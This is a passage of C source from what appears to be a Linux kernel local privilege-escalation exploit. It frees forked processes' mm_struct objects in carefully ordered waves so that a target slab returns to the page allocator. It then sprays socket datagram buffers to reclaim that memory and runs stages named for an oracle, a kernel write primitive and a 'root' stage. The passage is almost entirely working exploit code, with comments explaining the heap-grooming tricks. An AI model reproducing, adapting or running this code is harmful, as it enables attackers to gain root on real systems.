    printf("[rc] sockets ready burst=%d spray=%d t=%llums\n",
           g_burst_socks, g_spray_socks, (unsigned long long)(now_ms() - t0));
    fflush(stdout);

    /* ---- 5b. prefill kmalloc-4096 (the skb-data cache) -----------------
     * Dgram data objects are kmalloc-4096 (3712 + 0x180 skb_shared_info).
     * Sending dgrams BEFORE S is freed drains every free object sitting in
     * kmalloc-4096's per-CPU slab and node partial list, so the first dgram
     * sent after wave2 must allocate a fresh order-3 slab -- which is S
     * (buddy LIFO head).  A short topup after wave1 re-drains whatever the
     * wave1 churn handed back.  Each post-wave2 dgram goes to its own burst
     * socket (1 dgram per socket) so MSG_PEEK on the queue head sees it. */
    int pre1 = 0, pre2 = 0;
    if (g_do_spray && g_prefill > 0) {
        for (int i = 0; i < g_spray_socks && pre1 < g_prefill; i++) {
            for (int k = 0; k < 4096 && pre1 < g_prefill; k++) {
                *(uint32_t *)(payload + RC_IDX_OFF) = (uint32_t)pre1;
                if (send(g_sv[i][0], payload, SPRAY_LEN, MSG_DONTWAIT) != (ssize_t)SPRAY_LEN)
                    break;
                pre1++;
            }
        }
        printf("[rc] prefill#1 sent=%d t=%llums\n", pre1,
               (unsigned long long)(now_ms() - t0));
        fflush(stdout);
    }

    /* ---- 6. free sleeper mm_structs in two waves -----------------------
     * Wave 1 (pre children, fork order): each full slab freezes onto the CPU3
     * cpu_partial list; once pobjects > 13 the list is drained and S's slab
     * (frozen first by the leak child's exit, still holding post children)
     * moves to the node partial list unfrozen.
     * Wave 2 (post children): frees S's remaining objects; the last free on
     * the node-partial slab sees nr_partial >= min_partial -> discard_slab
     * -> S returns to buddy (LIFO head). */
    uint64_t tfree = now_ms();
    int pre_n_actual = post_start;
    kill_reap_seq(pids, pre_n_actual);
    printf("[rc] wave1 (pre) reaped %d t=%llums (%llums)\n", pre_n_actual,
           (unsigned long long)(now_ms() - t0),
           (unsigned long long)(now_ms() - tfree));
    fflush(stdout);
    memdbg("wave1");
    if (g_do_spray && g_topup > 0) {
        for (int i = 0; i < g_spray_socks && pre2 < g_topup; i++) {
            for (int k = 0; k < 4096 && pre2 < g_topup; k++) {
                *(uint32_t *)(payload + RC_IDX_OFF) = (uint32_t)(pre1 + pre2);
                if (send(g_sv[i][0], payload, SPRAY_LEN, MSG_DONTWAIT) != (ssize_t)SPRAY_LEN)
                    break;
                pre2++;
            }
        }
        printf("[rc] prefill#2 sent=%d t=%llums\n", pre2,
               (unsigned long long)(now_ms() - t0));
        fflush(stdout);
    }
    memdbg("pre_w2");
    uint64_t tw2 = now_ms();
    if (g_keep_partial && g_bpids && g_bn > 0) {
        if (g_batch_posts) {
            /* Fast variant: batch-kill the ballast-pick (one per 36) and reap
             * them, then batch-kill ALL post sleepers.  The whole node-partial
             * window shrinks from ~350ms to a few ms, so a system fork can't
             * steal S / drop nr_partial below 5 before S's last free. */
            int post_total = npids - pre_n_actual;
            pid_t bkill[32];
            int bk = 0;
            for (int i = 0; i < g_bn && bk < 16; i += (int)MM_OBJS) {
                pid_t p = g_bpids[i];
                if (p > 0) { kill(p, SIGKILL); bkill[bk++] = p; g_bpids[i] = -1; }
            }
            printf("[rc] fast ballast killed=%d t=%llums\n", bk,
                   (unsigned long long)(now_ms() - t0));
            fflush(stdout);
            for (int k = 0; k < bk; k++) waitpid(bkill[k], NULL, 0);
            printf("[rc] fast ballast reaped=%d t=%llums\n", bk,
                   (unsigned long long)(now_ms() - t0));
            fflush(stdout);
            memdbg("after_ballast");
            for (int i = 0; i < post_total; i++) {
                pid_t p = pids[pre_n_actual + i];
                if (p > 0) kill(p, SIGKILL);
            }
            printf("[rc] fast wave2 killed=%d t=%llums\n", post_total,
                   (unsigned long long)(now_ms() - t0));
            fflush(stdout);
            for (int i = 0; i < post_total; i++) {
                pid_t p = pids[pre_n_actual + i];
                if (p > 0) { waitpid(p, NULL, 0); pids[pre_n_actual + i] = -1; }
            }
            printf("[rc] wave2 (post) reaped %d t=%llums (fast kill+reap %llums)\n",
                   post_total, (unsigned long long)(now_ms() - t0),
                   (unsigned long long)(now_ms() - tw2));
            fflush(stdout);
            memdbg("wave2");
            goto after_wave2;
        }
        /* The leak child's mm sat at object j of S; the first (35 - j) post
         * sleepers filled the rest of S.  Free everything else first, then
         * build node-partial ballast right before S empties, then free the
         * S slab's posts last so S hits discard_slab() immediately. */
        int post_total = npids - pre_n_actual;
        int j = (int)(mm_off / MM_STRIDE);
        if (j >= (int)MM_OBJS) j = (int)MM_OBJS - 1;
        int rS = (int)MM_OBJS - 1 - j;
        if (rS > post_total) rS = post_total;
        if (rS < 0) rS = 0;
        /* 1) non-S post slabs, reverse order */
        for (int i = post_total - 1; i >= rS; i--) {
            pid_t p = pids[pre_n_actual + i];
            if (p <= 0) continue;
            kill(p, SIGKILL);
            waitpid(p, NULL, 0);
            pids[pre_n_actual + i] = -1;
        }
        /* 2) partialize 16 ballast slabs (1 free object each, 35 live):
         *    freeze -> put_cpu_partial crosses cpu_partial=13 -> one
         *    unfreeze_partials drain -> 14 slabs (inuse=35) go to node
         *    partial list -> nr_partial >= min_partial=5 */
        int bk = 0;
        for (int i = 0; i < g_bn && bk < 16; i += (int)MM_OBJS) {
            pid_t p = g_bpids[i];
            if (p <= 0) continue;
            kill(p, SIGKILL);
            waitpid(p, NULL, 0);
            g_bpids[i] = -1;
            bk++;
        }
        printf("[rc] ballast partialized=%d t=%llums\n", bk,
               (unsigned long long)(now_ms() - t0));
        fflush(stdout);
        /* 3) S-slab posts last: S empties on the final free -> discard */
        for (int i = rS - 1; i >= 0; i--) {
            pid_t p = pids[pre_n_actual + i];
            if (p <= 0) continue;
            kill(p, SIGKILL);
            waitpid(p, NULL, 0);
            pids[pre_n_actual + i] = -1;
        }
        printf("[rc] wave2 (post) reaped %d s_posts=%d j=%d t=%llums (kill+reap %llums)\n",
               post_total, rS, j, (unsigned long long)(now_ms() - t0),
               (unsigned long long)(now_ms() - tw2));
    } else {
        kill_reap_seq(pids + pre_n_actual, npids - pre_n_actual);
        printf("[rc] wave2 (post) reaped %d t=%llums (kill+reap %llums)\n",
               npids - pre_n_actual, (unsigned long long)(now_ms() - t0),
               (unsigned long long)(now_ms() - tw2));
    }
after_wave2:
    fflush(stdout);
    if (!g_batch_posts) memdbg("wave2");

    /* ---- 7. burst dgrams right after the free -> claim S in a fresh slab */
    if (g_do_spray) {
        uint64_t ts = now_ms();
        if (g_max_dgrams < 1) g_max_dgrams = 1;
        for (int i = 0; i < g_burst_socks && g_burst_sent < g_max_dgrams; i++) {
            *(uint32_t *)(payload + RC_IDX_OFF) = (uint32_t)(pre1 + pre2 + g_burst_sent);
            if (send(g_bv[i][0], payload, SPRAY_LEN, MSG_DONTWAIT) == (ssize_t)SPRAY_LEN)
                g_burst_sent++;
        }
        printf("[rc] burst sent=%d (prefill %d+%d) total=%d t=%llums in %llums\n",
               g_burst_sent, pre1, pre2, pre1 + pre2 + g_burst_sent,
               (unsigned long long)(now_ms() - t0),
               (unsigned long long)(now_ms() - ts));
        fflush(stdout);
        memdbg("burst");
        if (g_do_peek) peek_scan(S);
    }
after_burst:

    /* ---- stage 6: oracle + write-primitive tests (+ task leak) ---------- */
    if (g_root_mode) {
        int rc = stage6_root(S);
        printf("[s6] root rc=%d t=%llums\n", rc,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        if (g_hold) {
            printf("[s6] holding (pause); reboot to recover\n");
            fflush(stdout);
            for (;;) pause();
        }
        return rc;
    }

    /* ---- 7a2. stage 3 marker: stamp/trigger walk -> kernel write into S --- */
    if (g_oracle) {
        int rc = stage3_oracle(S);
        printf("[s3o] oracle rc=%d t=%llums\n", rc,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        if (g_hold) {
            printf("[s3o] holding (pause); reboot to recover\n");
            fflush(stdout);
            for (;;) pause();
        }
        return rc;
    }
    if (g_marker) {
        int rc = stage3_marker(S);
        printf("[s3] marker rc=%d t=%llums\n", rc,
               (unsigned long long)(now_ms() - g_t0));
        fflush(stdout);
        if (g_hold) {
            printf("[s3] holding (pause); reboot to recover\n");
            fflush(stdout);
            for (;;) pause();
        }
        return rc;
    }

    /* ---- 7b. cheap-oracle sweep: where does S sit in the mm cache? ---- */
    if (g_sweep) {
        int total = 0, hits = 0;
        printf("[rc] sweep start: jump=%d step=%d rounds=%d threads=%d\n",
               g_sweep_jump, g_sweep_step, g_sweep_rounds, g_oracle_threads);
        fflush(stdout);
        for (int i = 0; i < g_sweep_jump && npids < RC_MAX_PIDS; i++) {
            pid_t p = fork_sleeper();
            if (p > 0) pids[npids++] = p;
        }
        total += g_sweep_jump;
        for (int r = 0; r < g_sweep_rounds; r++) {
            struct oshm *sh = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                   MAP_SHARED | MAP_ANONYMOUS, -1, 0);
            if (sh == MAP_FAILED) break;
            memset(sh, 0, 4096);
            pid_t c = oracle_spawn(sh, g_oracle_threads);
            if (c <= 0) { printf("[rc] sweep fork failed errno=%d\n", errno); break; }
            int w = 0;
            while (!__atomic_load_n(&sh->ready, __ATOMIC_ACQUIRE) && w++ < 5000)
                usleep(1000);
            if (!__atomic_load_n(&sh->ready, __ATOMIC_ACQUIRE)) {
                printf("[rc] sweep child not ready\n");
                kill(c, SIGKILL);
                waitpid(c, NULL, 0);
                break;
            }
            int hitj = -1;
            uint64_t fast = 0, om1 = 0, om2 = 0;
            int hit = helper_oracle(S, &hitj, &fast, &om1, &om2);
            total += 1;
            printf("[rc] sweep r=%d alloc=%d made=%d hit=%d j=%d fast=%llu max1=%llu max2=%llu t=%llums\n",
                   r, total, sh->made, hit, hitj,
                   (unsigned long long)fast, (unsigned long long)om1,
                   (unsigned long long)om2,
                   (unsigned long long)(now_ms() - t0));
            fflush(stdout);
            __atomic_store_n(&sh->done, 1, __ATOMIC_RELEASE);
            if (npids < RC_MAX_PIDS) pids[npids++] = c;
            if (hit) hits++;
            for (int i = 0; i < g_sweep_step && npids < RC_MAX_PIDS; i++) {
                pid_t p = fork_sleeper();
                if (p > 0) pids[npids++] = p;
            }
            total += g_sweep_step;
            if (hits >= 3) break;
        }
        printf("[rc] sweep done hits=%d\n", hits);
        fflush(stdout);
    }

    /* ---- 7c. batch probe: grab S as mm slab and test every step ------ */
    if (g_batch > 0) {
        run_batch(S, "batch");
        if (g_drain_recheck) {
            int dn = drain_all();
            printf("[rc] drain consumed %d dgrams t=%llums\n", dn,
                   (unsigned long long)(now_ms() - g_t0));
            fflush(stdout);
            run_batch(S, "recheck");
        }
    }

    /* ---- 8. optional probe: new mm slab must NOT be S anymore --------- */
    if (g_do_probe) {
        int did_probe = 0;
        /* optional warm-up: fork K sleepers so the probe child's mm slab is
           the (K/36 + 1)-th slab handed out after wave2.  K must be large
           enough to burn the active slab's leftover freelist AND all node
           partial slabs (~34 + 215 objects), otherwise the probe just takes
           a leftover slot and the test is meaningless. */
        if (g_probe_warm > 0) {
            did_probe = 1;
            pid_t *wp = calloc((size_t)g_probe_warm, sizeof(pid_t));
            int nw = 0;
            for (int i = 0; i < g_probe_warm; i++) {
                pid_t p = fork_sleeper();
                if (p <= 0) break;
                wp[nw++] = p;
            }
            printf("[rc] probe warm forked=%d t=%llums\n", nw,
                   (unsigned long long)(now_ms() - t0));
            fflush(stdout);
            /* keep them alive while the probe leaks; kill afterwards */
            struct ks_out *po = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                     MAP_SHARED | MAP_ANONYMOUS, -1, 0);
            if (po != MAP_FAILED) {
                memset(po, 0, 4096);
                pid_t pr = fork();
                if (pr == 0) { ks_worker(po); pin_cpu(g_parent_cpu); _exit(0); }
                int gw = 0;
                while (!po->done && gw++ < 180000) usleep(1000);
                waitpid(pr, NULL, 0);
                uint64_t pmm = po->mm, pslab = pmm & ~(SLAB_BYTES - 1);
                printf("[rc] probe(warm=%d) mm=%#llx slab=%#llx done=%d model_ok=%d -> %s\n",
                       g_probe_warm, (unsigned long long)pmm, (unsigned long long)pslab,
                       po->done, po->model_ok,
                       (pmm && pslab == S) ? "S_IS_NEW_MM_SLAB (S was discarded to buddy head!)"
                                           : "not_S");
            }
            kill_reap_all(wp, nw);
            free(wp);
        }
        if (!did_probe) {
        struct ks_out *po = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                                 MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (po != MAP_FAILED) {
            memset(po, 0, 4096);
            pid_t pr = fork();
            if (pr == 0) { ks_worker(po); pin_cpu(g_parent_cpu); _exit(0); }
            int gw = 0;
            while (!po->done && gw++ < 180000) usleep(1000);
            waitpid(pr, NULL, 0);
            uint64_t pmm = po->mm, pslab = pmm & ~(SLAB_BYTES - 1);
            printf("[rc] probe mm=%#llx slab=%#llx done=%d model_ok=%d -> %s\n",
                   (unsigned long long)pmm, (unsigned long long)pslab,
                   po->done, po->model_ok,
                   (pmm && pslab == S) ? "S_STILL_FREE (BAD: spray missed S)"
                                       : "S_CONSUMED (good: new mm slab != S)");
        }
        }
    }

    printf("[rc] DONE t=%llums (exiting frees queued dgrams)\n",
           (unsigned long long)(now_ms() - t0));
    return 0;
}
